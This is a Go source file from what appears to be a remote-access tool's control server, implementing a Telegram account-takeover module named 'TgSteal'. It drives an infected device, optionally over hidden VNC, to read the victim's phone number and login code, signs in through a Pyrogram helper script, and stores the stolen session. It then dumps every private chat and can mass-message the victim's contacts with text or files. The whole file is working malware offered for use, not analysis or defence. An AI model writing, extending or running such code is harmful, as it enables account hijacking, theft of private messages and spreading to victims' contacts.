package main

import (
	"bufio"
	"context"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"time"
)

type TgStealStatus string

const (
	tgsRunning   TgStealStatus = "running"
	tgsWaitPhone TgStealStatus = "wait_phone"
	tgsWaitCode  TgStealStatus = "wait_code"
	tgsDone      TgStealStatus = "done"
	tgsFailed    TgStealStatus = "failed"
	tgsCancelled TgStealStatus = "cancelled"
)

type TgStealSession struct {
	ID            string        `json:"id"`
	UID           string        `json:"uid"`
	Status        TgStealStatus `json:"status"`
	Steps         []string      `json:"steps"`
	Phone         string        `json:"phone,omitempty"`
	FallbackPhone string        `json:"fallback_phone,omitempty"`
	Session       string          `json:"session,omitempty"`
	Chats         json.RawMessage `json:"chats,omitempty"`
	Error         string          `json:"error,omitempty"`
	HVNC          bool          `json:"hvnc"`
	StartedAt     time.Time     `json:"started_at"`
	// DumpLoading and DumpProgress are transient (not persisted).
	DumpLoading  bool   `json:"-"`
	DumpProgress string `json:"dump_progress,omitempty"`
	EndedAt       *time.Time    `json:"ended_at,omitempty"`

	mu        sync.Mutex
	phoneChan chan string
	codeChan  chan string
	cancel    context.CancelFunc
}

type TgStealStore struct {
	mu       sync.Mutex
	sessions map[string]*TgStealSession
	hub      *Hub
}

func NewTgStealStore(h *Hub) *TgStealStore {
	return &TgStealStore{
		sessions: make(map[string]*TgStealSession),
		hub:      h,
	}
}

func (s *TgStealStore) Start(uid string, hvnc bool, fallbackPhone string) (*TgStealSession, error) {
	id := stealRandHex(8)
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)

	sess := &TgStealSession{
		ID:            id,
		UID:           uid,
		Status:        tgsRunning,
		Steps:         []string{},
		HVNC:          hvnc,
		FallbackPhone: strings.TrimSpace(fallbackPhone),
		StartedAt:     time.Now().UTC(),
		phoneChan:     make(chan string, 1),
		codeChan:      make(chan string, 1),
		cancel:        cancel,
	}

	s.mu.Lock()
	s.sessions[id] = sess
	s.mu.Unlock()

	go s.run(ctx, sess)
	return sess, nil
}

func (s *TgStealStore) Cancel(id string) bool {
	s.mu.Lock()
	sess, ok := s.sessions[id]
	s.mu.Unlock()
	if !ok {
		return false
	}
	sess.cancel()
	s.mu.Lock()
	sess.mu.Lock()
	if sess.Status == tgsRunning || sess.Status == tgsWaitPhone || sess.Status == tgsWaitCode {
		sess.Status = tgsCancelled
		now := time.Now().UTC()
		sess.EndedAt = &now
	}
	sess.mu.Unlock()
	s.mu.Unlock()
	return true
}

// AckPhone — called by hub when device sends tg_phone_ack with the parsed phone.
func (s *TgStealStore) AckPhone(uid, phone string) {
	s.mu.Lock()
	var target *TgStealSession
	for _, sess := range s.sessions {
		if sess.UID == uid && (sess.Status == tgsWaitPhone) {
			target = sess
			break
		}
	}
	s.mu.Unlock()
	if target != nil {
		select {
		case target.phoneChan <- phone:
		default:
		}
	}
}

// AckCode — called by hub when device sends tg_code_ack with the read auth code.
func (s *TgStealStore) AckCode(uid, code string) {
	s.mu.Lock()
	var target *TgStealSession
	for _, sess := range s.sessions {
		if sess.UID == uid && sess.Status == tgsWaitCode {
			target = sess
			break
		}
	}
	s.mu.Unlock()
	if target != nil {
		select {
		case target.codeChan <- code:
		default:
		}
	}
}

// OwnsSession returns true if sessID belongs to uid (checks memory then disk).
func (s *TgStealStore) OwnsSession(sessID, uid string) bool {
	s.mu.Lock()
	sess := s.sessions[sessID]
	s.mu.Unlock()
	if sess != nil {
		return sess.UID == uid
	}
	for _, raw := range s.LoadHistory(uid) {
		var tmp struct {
			ID string `json:"id"`
		}
		if json.Unmarshal(raw, &tmp) == nil && tmp.ID == sessID {
			return true
		}
	}
	return false
}

func (s *TgStealStore) LoadHistory(uid string) []json.RawMessage {
	path := fmt.Sprintf("data/tg_steal_%s.json", uid)
	data, err := os.ReadFile(path)
	if err != nil {
		return []json.RawMessage{}
	}
	var list []json.RawMessage
	if json.Unmarshal(data, &list) != nil {
		return []json.RawMessage{}
	}
	return list
}

// ---------- internal helpers ----------

func (s *TgStealStore) step(sess *TgStealSession, msg string) {
	sess.mu.Lock()
	sess.Steps = append(sess.Steps, msg)
	sess.mu.Unlock()
	s.pushEvent(sess)
}

func (s *TgStealStore) fail(sess *TgStealSession, msg string) {
	sess.mu.Lock()
	sess.Status = tgsFailed
	sess.Error = msg
	now := time.Now().UTC()
	sess.EndedAt = &now
	sess.mu.Unlock()
	s.pushEvent(sess)
	s.save(sess)
}

func (s *TgStealStore) pushEvent(sess *TgStealSession) {
	sess.mu.Lock()
	payload := map[string]interface{}{
		"type":         "event",
		"event":        "tg_steal_event",
		"id":           sess.ID,
		"uid":          sess.UID,
		"status":       sess.Status,
		"steps":        sess.Steps,
		"phone":        sess.Phone,
		"session":      sess.Session,
		"chats":        sess.Chats, // json.RawMessage serialises as-is
		"error":        sess.Error,
		"hvnc":         sess.HVNC,
		"started_at":   sess.StartedAt,
		"ended_at":     sess.EndedAt,
		"dump_loading": sess.DumpLoading,
	}
	uid := sess.UID
	sess.mu.Unlock()

	s.hub.mu.Lock()
	s.hub.eventToUILocked(payload, uid)
	s.hub.mu.Unlock()
}

func (s *TgStealStore) save(sess *TgStealSession) {
	sess.mu.Lock()
	data, _ := json.Marshal(sess)
	id := sess.ID
	uid := sess.UID
	sess.mu.Unlock()

	path := fmt.Sprintf("data/tg_steal_%s.json", uid)
	existing := s.LoadHistory(uid)

	// Update existing entry for this session ID rather than appending a duplicate.
	updated := false
	for i, raw := range existing {
		var tmp struct {
			ID string `json:"id"`
		}
		if json.Unmarshal(raw, &tmp) == nil && tmp.ID == id {
			existing[i] = json.RawMessage(data)
			updated = true
			break
		}
	}
	if !updated {
		existing = append(existing, json.RawMessage(data))
	}

	out, _ := json.Marshal(existing)
	_ = os.WriteFile(path, out, 0600)
}

// DumpChats connects to Telegram using the stored session file and fetches
// all private chats with their message history, then pushes the updated event.
func (s *TgStealStore) DumpChats(sessID, uid string) {
	// Find the session in memory, or reconstruct it from the disk history.
	s.mu.Lock()
	sess := s.sessions[sessID]
	s.mu.Unlock()

	if sess == nil {
		history := s.LoadHistory(uid)
		for _, raw := range history {
			var tmp TgStealSession
			if json.Unmarshal(raw, &tmp) != nil {
				continue
			}
			if tmp.ID == sessID {
				sess = &tmp
				break
			}
		}
	}
	if sess == nil {
		return
	}

	sessionPath := filepath.Join("data/tg_sessions", sessID)
	ctx, cancel := context.WithTimeout(context.Background(), 120*time.Second)
	defer cancel()

	// Mark loading so the browser spinner survives intermediate step events.
	sess.mu.Lock()
	sess.DumpLoading = true
	sess.mu.Unlock()

	s.step(sess, "Загрузка чатов…")

	py, err := tgPythonBinary()
	if err != nil {
		sess.mu.Lock()
		sess.DumpLoading = false
		sess.mu.Unlock()
		s.step(sess, "Ошибка дампа: "+err.Error())
		return
	}
	script := filepath.Join(".", "tg_steal.py")
	cmd := exec.CommandContext(ctx, py, script, "dump", sessionPath)
	stdoutPipe, pipeErr := cmd.StdoutPipe()
	if pipeErr != nil {
		sess.mu.Lock()
		sess.DumpLoading = false
		sess.mu.Unlock()
		s.step(sess, "Ошибка дампа: stdout pipe: "+pipeErr.Error())
		return
	}
	var stderrBuf strings.Builder
	cmd.Stderr = &lockedWriter{w: &stderrBuf}
	if startErr := cmd.Start(); startErr != nil {
		sess.mu.Lock()
		sess.DumpLoading = false
		sess.mu.Unlock()
		s.step(sess, "Ошибка дампа: start: "+startErr.Error())
		return
	}

	// Read output line by line: progress lines arrive during enumeration,
	// the final line carries the full chats JSON.
	scanner := bufio.NewScanner(stdoutPipe)
	scanner.Buffer(make([]byte, 4<<20), 4<<20) // 4 MB — chats JSON can be large
	var finalResult map[string]interface{}
	for scanner.Scan() {
		var msg map[string]interface{}
		if json.Unmarshal([]byte(scanner.Text()), &msg) != nil {
			continue
		}
		if status, _ := msg["status"].(string); status == "progress" {
			done, _ := msg["done"].(float64)
			sess.mu.Lock()
			sess.DumpProgress = fmt.Sprintf("%d чатов…", int(done))
			sess.mu.Unlock()
			s.pushEvent(sess)
		} else {
			finalResult = msg
		}
	}
	cmd.Wait()

	// Always clear loading/progress before sending the final event.
	sess.mu.Lock()
	sess.DumpLoading = false
	sess.DumpProgress = ""
	sess.mu.Unlock()

	if finalResult == nil {
		detail := strings.TrimSpace(stderrBuf.String())
		if detail == "" {
			detail = "пустой вывод"
		}
		s.step(sess, "Ошибка дампа: "+detail)
		return
	}
	if pyErr, _ := finalResult["error"].(string); pyErr != "" {
		s.step(sess, "Ошибка дампа: "+pyErr)
		return
	}

	var chatsRaw json.RawMessage
	if chatsVal, ok := finalResult["chats"]; ok && chatsVal != nil {
		if b, merr := json.Marshal(chatsVal); merr == nil {
			chatsRaw = b
		}
	}

	sess.mu.Lock()
	sess.Chats = chatsRaw
	var count int
	if chatsRaw != nil {
		var arr []json.RawMessage
		json.Unmarshal(chatsRaw, &arr)
		count = len(arr)
	}
	sess.mu.Unlock()

	s.step(sess, fmt.Sprintf("Чаты загружены: %d", count))
	s.save(sess)
}

// tgPythonBinary finds python3 or python in PATH.
func tgPythonBinary() (string, error) {
	candidates := []string{"python3", "python"}
	if runtime.GOOS == "windows" {
		candidates = []string{"python", "python3"}
	}
	for _, name := range candidates {
		if p, err := exec.LookPath(name); err == nil {
			return p, nil
		}
	}
	return "", fmt.Errorf("python not found in PATH")
}

// tgRunPyrogram runs tg_steal.py with given args and returns the decoded JSON output.
// Python prints JSON to stdout even on fatal errors (outer exception handler), so we
// always try to parse stdout first before surfacing the exit-code error.
func tgRunPyrogram(ctx context.Context, args ...string) (map[string]interface{}, error) {
	py, err := tgPythonBinary()
	if err != nil {
		return nil, err
	}
	script := filepath.Join(".", "tg_steal.py")
	cmdArgs := append([]string{script}, args...)
	cmd := exec.CommandContext(ctx, py, cmdArgs...)
	out, execErr := cmd.Output()

	trimmed := strings.TrimSpace(string(out))
	if trimmed != "" {
		var result map[string]interface{}
		if jsonErr := json.Unmarshal([]byte(trimmed), &result); jsonErr == nil {
			// Valid JSON from Python — return it regardless of exit code.
			// Caller checks result["error"].
			return result, nil
		}
	}

	// stdout wasn't valid JSON; surface as much detail as possible.
	if execErr != nil {
		if exitErr, ok := execErr.(*exec.ExitError); ok && len(exitErr.Stderr) > 0 {
			return nil, fmt.Errorf("%s", strings.TrimSpace(string(exitErr.Stderr)))
		}
		if trimmed != "" {
			return nil, fmt.Errorf("exit: %v — %s", execErr, trimmed)
		}
		return nil, execErr
	}
	return nil, fmt.Errorf("empty output from pyrogram")
}

func (s *TgStealStore) sendToDevice(uid string, msg map[string]any) error {
	s.hub.mu.Lock()
	defer s.hub.mu.Unlock()
	d := s.hub.devices[uid]
	if d == nil || !d.Online || d.conn == nil {
		return fmt.Errorf("device %s offline", uid)
	}
	writeLocked(d.conn, msg)
	return nil
}

// tgCheckConfig reads tg_config.json and returns an error string if it is not usable.
func tgCheckConfig() string {
	cfgPath := filepath.Join(".", "tg_config.json")
	data, err := os.ReadFile(cfgPath)
	if err != nil {
		return "tg_config.json не найден — создайте файл с api_id и api_hash с https://my.telegram.org"
	}
	var cfg map[string]interface{}
	if json.Unmarshal(data, &cfg) != nil {
		return "tg_config.json: невалидный JSON"
	}
	apiID, _ := cfg["api_id"].(float64)
	apiHash, _ := cfg["api_hash"].(string)
	if apiID == 0 || apiHash == "" {
		return "tg_config.json: заполните api_id и api_hash — получить на https://my.telegram.org → API development tools"
	}
	return ""
}

// normalizePhone strips spaces, dashes, and parentheses, keeping only the
// leading '+' and digits. Pyrogram / Telegram API requires E.164.
func normalizePhone(phone string) string {
	var b strings.Builder
	for i, c := range phone {
		if c == '+' && i == 0 {
			b.WriteRune(c)
		} else if c >= '0' && c <= '9' {
			b.WriteRune(c)
		}
	}
	s := b.String()
	if len(s) < 7 { // "+1" alone is not a valid phone
		return ""
	}
	return s
}

// ---------- main run loop ----------

func (s *TgStealStore) run(ctx context.Context, sess *TgStealSession) {
	defer sess.cancel()

	uid := sess.UID
	sessionDir := "data/tg_sessions"
	_ = os.MkdirAll(sessionDir, 0700)
	sessionPath := filepath.Join(sessionDir, sess.ID)

	// Stop HVNC automatically when steal finishes — success, fail, or timeout.
	// We set hvncStarted=true only after the command is actually sent, so a
	// config-check failure or early device-offline doesn't trigger a spurious stop.
	hvncStarted := false
	defer func() {
		if hvncStarted {
			_ = s.sendToDevice(uid, map[string]any{"type": "cmd", "action": "hvnc", "enabled": false})
		}
	}()

	// 0. Validate Pyrogram config before touching the device
	if cfgErr := tgCheckConfig(); cfgErr != "" {
		s.fail(sess, cfgErr)
		return
	}

	// 1. Optionally start HVNC
	if sess.HVNC {
		s.step(sess, "Starting HVNC stream")
		if err := s.sendToDevice(uid, map[string]any{"type": "cmd", "action": "hvnc", "enabled": true}); err != nil {
			s.fail(sess, "device offline: "+err.Error())
			return
		}
		hvncStarted = true
		time.Sleep(1 * time.Second)
	}

	// 2. Tell device to open Telegram and navigate to Profile → read phone
	s.step(sess, "Opening Telegram on device")
	if err := s.sendToDevice(uid, map[string]any{"type": "cmd", "action": "tg_steal_open"}); err != nil {
		s.fail(sess, "device offline: "+err.Error())
		return
	}

	sess.mu.Lock()
	sess.Status = tgsWaitPhone
	sess.mu.Unlock()
	s.pushEvent(sess)

	var phone string
	select {
	case <-ctx.Done():
		s.fail(sess, "timeout waiting for phone")
		return
	case phone = <-sess.phoneChan:
	}
	if phone == "" {
		sess.mu.Lock()
		phone = sess.FallbackPhone
		sess.mu.Unlock()
		if phone == "" {
			s.fail(sess, "could not read phone from device and no fallback number set")
			return
		}
		s.step(sess, "Phone not parsed from device, using fallback: "+phone)
	}

	// Normalize to E.164: keep leading '+' and digits only.
	normalized := normalizePhone(phone)
	if normalized == "" {
		s.fail(sess, "phone number invalid after normalization: "+phone)
		return
	}
	if normalized != phone {
		s.step(sess, fmt.Sprintf("Phone normalized: %s → %s", phone, normalized))
		phone = normalized
	}

	sess.mu.Lock()
	sess.Phone = phone
	sess.Status = tgsRunning
	sess.mu.Unlock()
	s.step(sess, "Phone: "+phone)

	// 3-5. Run the interactive Pyrogram steal flow:
	//   send_code → wait for device to read code → sign_in
	// All three steps run in ONE Python process on ONE MTProto connection.
	// Two separate processes ("request" then "signin") triggered PHONE_CODE_EXPIRED
	// because Telegram's auth.signIn must be called on the same connection as
	// auth.sendCode. The interactive approach keeps the connection alive.
	if err := s.runInteractiveSteal(ctx, sess, phone, sessionPath); err != nil {
		s.fail(sess, err.Error())
		return
	}

	// Automatically kick off a chat dump now that the session is saved.
	// DumpChats runs its own context (120s) and pushes events when done.
	go s.DumpChats(sess.ID, uid)
}

// runInteractiveSteal starts tg_steal.py steal <phone> <session_path>, keeps
// the process alive while the device reads the auth code, then pipes the code
// in over stdin — all on one Pyrogram/MTProto connection.
func (s *TgStealStore) runInteractiveSteal(ctx context.Context, sess *TgStealSession, phone, sessionPath string) error {
	py, err := tgPythonBinary()
	if err != nil {
		return err
	}
	script := filepath.Join(".", "tg_steal.py")
	cmd := exec.CommandContext(ctx, py, script, "steal", phone, sessionPath)

	stdinPipe, err := cmd.StdinPipe()
	if err != nil {
		return fmt.Errorf("stdin pipe: %w", err)
	}
	stdoutPipe, err := cmd.StdoutPipe()
	if err != nil {
		return fmt.Errorf("stdout pipe: %w", err)
	}
	// Capture stderr for diagnostics but don't block on it.
	stderrBuf := &strings.Builder{}
	cmd.Stderr = &lockedWriter{w: stderrBuf}

	if err := cmd.Start(); err != nil {
		return fmt.Errorf("python start: %w", err)
	}
	defer func() {
		stdinPipe.Close()
		cmd.Process.Kill() //nolint — already waited below on success path
		cmd.Wait()
	}()

	scanner := bufio.NewScanner(stdoutPipe)

	// --- Step 3: read code_sent line ---
	s.step(sess, fmt.Sprintf("Pyrogram: sending code to %s", phone))
	if !scanner.Scan() {
		detail := strings.TrimSpace(stderrBuf.String())
		if detail != "" {
			return fmt.Errorf("pyrogram error: %s", detail)
		}
		return fmt.Errorf("pyrogram exited before sending code")
	}
	var line1 map[string]interface{}
	if err := json.Unmarshal([]byte(scanner.Text()), &line1); err != nil {
		return fmt.Errorf("pyrogram bad JSON: %s", scanner.Text())
	}
	if pyErr, _ := line1["error"].(string); pyErr != "" {
		return fmt.Errorf("pyrogram error: %s", pyErr)
	}
	if line1["status"] != "code_sent" {
		return fmt.Errorf("pyrogram unexpected response: %s", scanner.Text())
	}
	s.step(sess, "Code sent to device")

	// --- Step 4: tell device to read the code ---
	if err := s.sendToDevice(sess.UID, map[string]any{"type": "cmd", "action": "tg_steal_read_code"}); err != nil {
		return fmt.Errorf("device offline: %s", err.Error())
	}
	sess.mu.Lock()
	sess.Status = tgsWaitCode
	sess.mu.Unlock()
	s.pushEvent(sess)

	var code string
	select {
	case <-ctx.Done():
		return fmt.Errorf("timeout waiting for auth code")
	case code = <-sess.codeChan:
	}
	if code == "" {
		return fmt.Errorf("could not read auth code from device")
	}
	s.step(sess, "Code received: "+code)

	sess.mu.Lock()
	sess.Status = tgsRunning
	sess.mu.Unlock()

	// --- Step 5: send code to Python over stdin, read result ---
	s.step(sess, "Signing in via Pyrogram")
	if _, err := fmt.Fprintln(stdinPipe, code); err != nil {
		return fmt.Errorf("failed to write code to python: %w", err)
	}
	stdinPipe.Close()

	if !scanner.Scan() {
		detail := strings.TrimSpace(stderrBuf.String())
		if detail != "" {
			return fmt.Errorf("pyrogram signin: %s", detail)
		}
		return fmt.Errorf("pyrogram exited before signin result")
	}
	var line2 map[string]interface{}
	if err := json.Unmarshal([]byte(scanner.Text()), &line2); err != nil {
		return fmt.Errorf("pyrogram signin bad JSON: %s", scanner.Text())
	}
	if pyErr, _ := line2["error"].(string); pyErr != "" {
		return fmt.Errorf("pyrogram signin: %s", pyErr)
	}
	sessionStr, _ := line2["session_string"].(string)
	if sessionStr == "" {
		return fmt.Errorf("pyrogram signin: empty session string")
	}

	// Parse and store chats dump (optional — session is valid even if dump is absent).
	var chatsRaw json.RawMessage
	if chatsVal, ok := line2["chats"]; ok && chatsVal != nil {
		if b, merr := json.Marshal(chatsVal); merr == nil {
			chatsRaw = b
		}
	}

	cmd.Wait() // clean exit

	// --- Step 6: done ---
	sess.mu.Lock()
	sess.Status = tgsDone
	sess.Session = sessionStr
	sess.Chats = chatsRaw
	now := time.Now().UTC()
	sess.EndedAt = &now
	sess.mu.Unlock()
	s.step(sess, "Session saved")
	s.save(sess)
	return nil
}

// BroadcastSession sends text+file to all private chats of a completed steal session.
// filePath is the caller's temp file; caller removes it after return.
func (s *TgStealStore) BroadcastSession(sessID, uid, text, filePath string) {
	sessionPath := filepath.Join("data/tg_sessions", sessID)

	push := func(loading bool, progress string, sent, failed, total int, errMsg string) {
		payload := map[string]interface{}{
			"type":     "event",
			"event":    "tg_broadcast_event",
			"id":       sessID,
			"uid":      uid,
			"loading":  loading,
			"progress": progress,
			"sent":     sent,
			"failed":   failed,
			"total":    total,
			"error":    errMsg,
		}
		s.hub.mu.Lock()
		s.hub.eventToUILocked(payload, uid)
		s.hub.mu.Unlock()
	}

	push(true, "Рассылка…", 0, 0, 0, "")

	py, err := tgPythonBinary()
	if err != nil {
		push(false, "", 0, 0, 0, err.Error())
		return
	}
	script := filepath.Join(".", "tg_steal.py")
	cmdArgs := []string{script, "broadcast", sessionPath, text}
	if filePath != "" {
		cmdArgs = append(cmdArgs, filePath)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Minute)
	defer cancel()
	cmd := exec.CommandContext(ctx, py, cmdArgs...)
	stdoutPipe, pipeErr := cmd.StdoutPipe()
	if pipeErr != nil {
		push(false, "", 0, 0, 0, "stdout pipe: "+pipeErr.Error())
		return
	}
	var stderrBuf strings.Builder
	cmd.Stderr = &lockedWriter{w: &stderrBuf}
	if startErr := cmd.Start(); startErr != nil {
		push(false, "", 0, 0, 0, "start: "+startErr.Error())
		return
	}

	scanner := bufio.NewScanner(stdoutPipe)
	scanner.Buffer(make([]byte, 1<<20), 1<<20)
	var finalResult map[string]interface{}
	for scanner.Scan() {
		var msg map[string]interface{}
		if json.Unmarshal([]byte(scanner.Text()), &msg) != nil {
			continue
		}
		status, _ := msg["status"].(string)
		sent := int(tgFloatVal(msg["sent"]))
		failed := int(tgFloatVal(msg["failed"]))
		total := int(tgFloatVal(msg["total"]))
		if status == "progress" {
			push(true, fmt.Sprintf("Отправлено %d / %d", sent+failed, total), sent, failed, total, "")
		} else {
			finalResult = msg
		}
	}
	cmd.Wait()

	if finalResult == nil {
		detail := strings.TrimSpace(stderrBuf.String())
		if detail == "" {
			detail = "пустой вывод"
		}
		push(false, "", 0, 0, 0, detail)
		return
	}
	if pyErr, _ := finalResult["error"].(string); pyErr != "" {
		push(false, "", 0, 0, 0, pyErr)
		return
	}
	sent := int(tgFloatVal(finalResult["sent"]))
	failed := int(tgFloatVal(finalResult["failed"]))
	total := int(tgFloatVal(finalResult["total"]))
	push(false, fmt.Sprintf("Отправлено %d / %d, ошибок: %d", sent, total, failed), sent, failed, total, "")
}

func tgFloatVal(v interface{}) float64 {
	f, _ := v.(float64)
	return f
}

// lockedWriter wraps a strings.Builder with a mutex for concurrent stderr capture.
type lockedWriter struct {
	mu sync.Mutex
	w  *strings.Builder
}

func (lw *lockedWriter) Write(p []byte) (int, error) {
	lw.mu.Lock()
	defer lw.mu.Unlock()
	return lw.w.Write(p)
}
